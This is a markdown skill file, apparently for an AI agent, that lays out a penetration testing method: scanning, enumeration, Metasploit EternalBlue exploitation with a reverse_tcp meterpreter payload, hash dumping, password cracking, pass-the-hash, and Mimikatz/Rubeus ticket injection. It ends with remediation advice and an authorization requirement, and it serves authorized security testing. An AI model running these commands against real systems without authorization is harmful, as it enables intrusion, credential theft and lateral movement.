---
name: network-penetration-testing
description: Professional skills and methodologies for network penetration testing
version: 1.0.0
---

# Network Penetration Testing

## Overview

Network penetration testing is a critical component in assessing the security of network infrastructure. This skill set provides methods, tools, and best practices for conducting network penetration tests.

## Scope of Testing

### 1. Information Gathering

**Checklist Items:**
- Network Topology
- Host Discovery
- Port Scanning
- Service Identification

### 2. Vulnerability Scanning

**Checklist Items:**
- System Vulnerabilities
- Service Vulnerabilities
- Configuration Errors
- Weak Passwords

### 3. Exploitation

**Checklist Items:**
- Remote Code Execution (RCE)
- Privilege Escalation
- Lateral Movement
- Persistence

## Information Gathering

### Network Scanning

**Using Nmap:**
```bash
# Host Discovery
nmap -sn 192.168.1.0/24

# Port Scanning
nmap -sS -p- 192.168.1.100

# Service Identification
nmap -sV -sC 192.168.1.100

# OS Detection
nmap -O 192.168.1.100

# Comprehensive Scan
nmap -sS -sV -sC -O -p- 192.168.1.100
```

**Using Masscan:**
```bash
# Fast Port Scanning
masscan -p1-65535 192.168.1.0/24 --rate=1000
```

### Service Enumeration

**SMB Enumeration:**
```bash
# Enumerate SMB Shares
smbclient -L //192.168.1.100 -N

# Enumerate SMB Users
enum4linux -U 192.168.1.100

# Using Nmap Scripts
nmap --script smb-enum-shares,smb-enum-users 192.168.1.100
```

**RPC Enumeration:**
```bash
# Enumerate RPC Services
rpcclient -U "" -N 192.168.1.100

# Using Nmap Scripts
nmap --script rpc-enum 192.168.1.100
```

**SNMP Enumeration:**
```bash
# SNMP Walk
snmpwalk -v2c -c public 192.168.1.100

# Using onesixtyone
onesixtyone -c wordlist.txt 192.168.1.0/24
```

## Vulnerability Scanning

### Using Nessus

```bash
# Start Nessus
# Access Web Interface
# Create Scan Task
# Analyze Scan Results
```

### Using OpenVAS

```bash
# Start OpenVAS
gvm-setup

# Access Web Interface
# Create Scan Task
# Analyze Scan Results
```

### Using Nmap Scripts

```bash
# Vulnerability Scanning
nmap --script vuln 192.168.1.100

# Specific Vulnerability Scanning
nmap --script smb-vuln-ms17-010 192.168.1.100

# All Scripts
nmap --script all 192.168.1.100
```

## Exploitation

### Metasploit

**Basic Usage:**
```bash
# Start Metasploit
msfconsole

# Search for Exploits
search ms17-010

# Use Module
use exploit/windows/smb/ms17_010_eternalblue

# Set Parameters
set RHOSTS 192.168.1.100
set PAYLOAD windows/x64/meterpreter/reverse_tcp
set LHOST 192.168.1.10
set LPORT 4444

# Execute
exploit
```

**Post-Exploitation:**
```bash
# Gather System Information
sysinfo

# Obtain System Privileges
getsystem

# Migrate Process
migrate <pid>

# Dump Hashes
hashdump

# Gather Passwords
run post/windows/gather/smart_hashdump
```

### Common Exploits

**EternalBlue:**
```bash
# Using Metasploit
use exploit/windows/smb/ms17_010_eternalblue

# Using Standalone Tool
python eternalblue.py 192.168.1.100
```

**BlueKeep:**
```bash
# Using Metasploit
use exploit/windows/rdp/cve_2019_0708_bluekeep_rce
```

**SMBGhost:**
```bash
# Using Standalone Tool
python smbghost.py 192.168.1.100
```

## Lateral Movement

### Password Cracking

**Using Hashcat:**
```bash
# Crack NTLM Hashes
hashcat -m 1000 hashes.txt wordlist.txt

# Crack LM Hashes
hashcat -m 3000 hashes.txt wordlist.txt

# Use Rules
hashcat -m 1000 hashes.txt wordlist.txt -r rules/best64.rule
```

**Using John:**
```bash
# Crack Hashes
john hashes.txt

# Use Dictionary
john --wordlist=wordlist.txt hashes.txt

# Use Rules
john --wordlist=wordlist.txt --rules hashes.txt
```

### Pass-the-Hash

**Using Impacket:**
```bash
# SMB Pass-the-Hash
python smbexec.py -hashes :<hash> domain/user@target

# WMI Pass-the-Hash
python wmiexec.py -hashes :<hash> domain/user@target

# RDP Pass-the-Hash
xfreerdp /u:user /pth:<hash> /v:target
```

### Ticket Passing

**Using Mimikatz:**
```bash
# Extract Tickets
sekurlsa::tickets /export

# Inject Ticket
kerberos::ptt ticket.kirbi
```

**Using Rubeus:**
```bash
# Request Ticket
Rubeus.exe asktgt /user:user /domain:domain /rc4:hash

# Inject Ticket
Rubeus.exe ptt /ticket:ticket.kirbi
```

## Tool Usage

### Nmap

```bash
# Comprehensive Scan
nmap -sS -sV -sC -O -p- -T4 target

# Stealth Scan
nmap -sS -T2 -f -D RND:10 target

# UDP Scan
nmap -sU -p- target
```

### Metasploit

```bash
# Start Framework
msfconsole

# Initialize Database
msfdb init

# Import Scan Results
db_import nmap.xml

# View Hosts
hosts

# View Services
services
```

### Burp Suite

**Network Scanning:**
1. Configure Proxy
2. Browse Target Network
3. Analyze Traffic
4. Active Scanning

## Testing Checklist

### Information Gathering
- [ ] Network Topology Discovery
- [ ] Host Discovery
- [ ] Port Scanning
- [ ] Service Identification
- [ ] OS Detection

### Vulnerability Scanning
- [ ] System Vulnerability Scan
- [ ] Service Vulnerability Scan
- [ ] Configuration Error Check
- [ ] Weak Password Check

### Exploitation
- [ ] Remote Code Execution
- [ ] Privilege Escalation
- [ ] Lateral Movement
- [ ] Persistence

## Common Security Issues

### 1. Unpatched Systems

**Issues:**
- System not updated in a timely manner
- Known vulnerabilities present
- Improper patch management

**Remediation:**
- Install patches promptly
- Establish patch management processes
- Perform regular security updates

### 2. Weak Passwords

**Issues:**
- Default passwords
- Simple passwords
- Password reuse

**Remediation:**
- Enforce strong password policies
- Enable multi-factor authentication (MFA)
- Rotate passwords regularly

### 3. Open Ports

**Issues:**
- Unnecessary ports open
- Services exposed
- Firewall misconfiguration

**Remediation:**
- Close unnecessary ports
- Implement firewall rules
- Use VPN for access

### 4. Configuration Errors

**Issues:**
- Default configurations
- Excessive permissions
- Improper service configurations

**Remediation:**
- Harden system configurations
- Follow security best practices
- Regular configuration audits

## Best Practices

### 1. Authorization

- Obtain written authorization
- Define testing scope clearly
- Establish communication channels

### 2. Data Protection

- Encrypt test data
- Use isolated environments
- Clean up after testing

### 3. Reporting

- Document all findings
- Provide remediation guidance
- Include risk assessments

## Legal Considerations

### Compliance Requirements

- Follow local laws and regulations
- Respect privacy rights
- Maintain confidentiality

### Ethical Guidelines

- Conduct authorized tests only
- Minimize impact on systems
- Report findings responsibly

## Conclusion

Network penetration testing is essential for maintaining robust security posture. By following these methodologies and best practices, organizations can effectively identify and remediate security vulnerabilities before they are exploited by malicious actors.
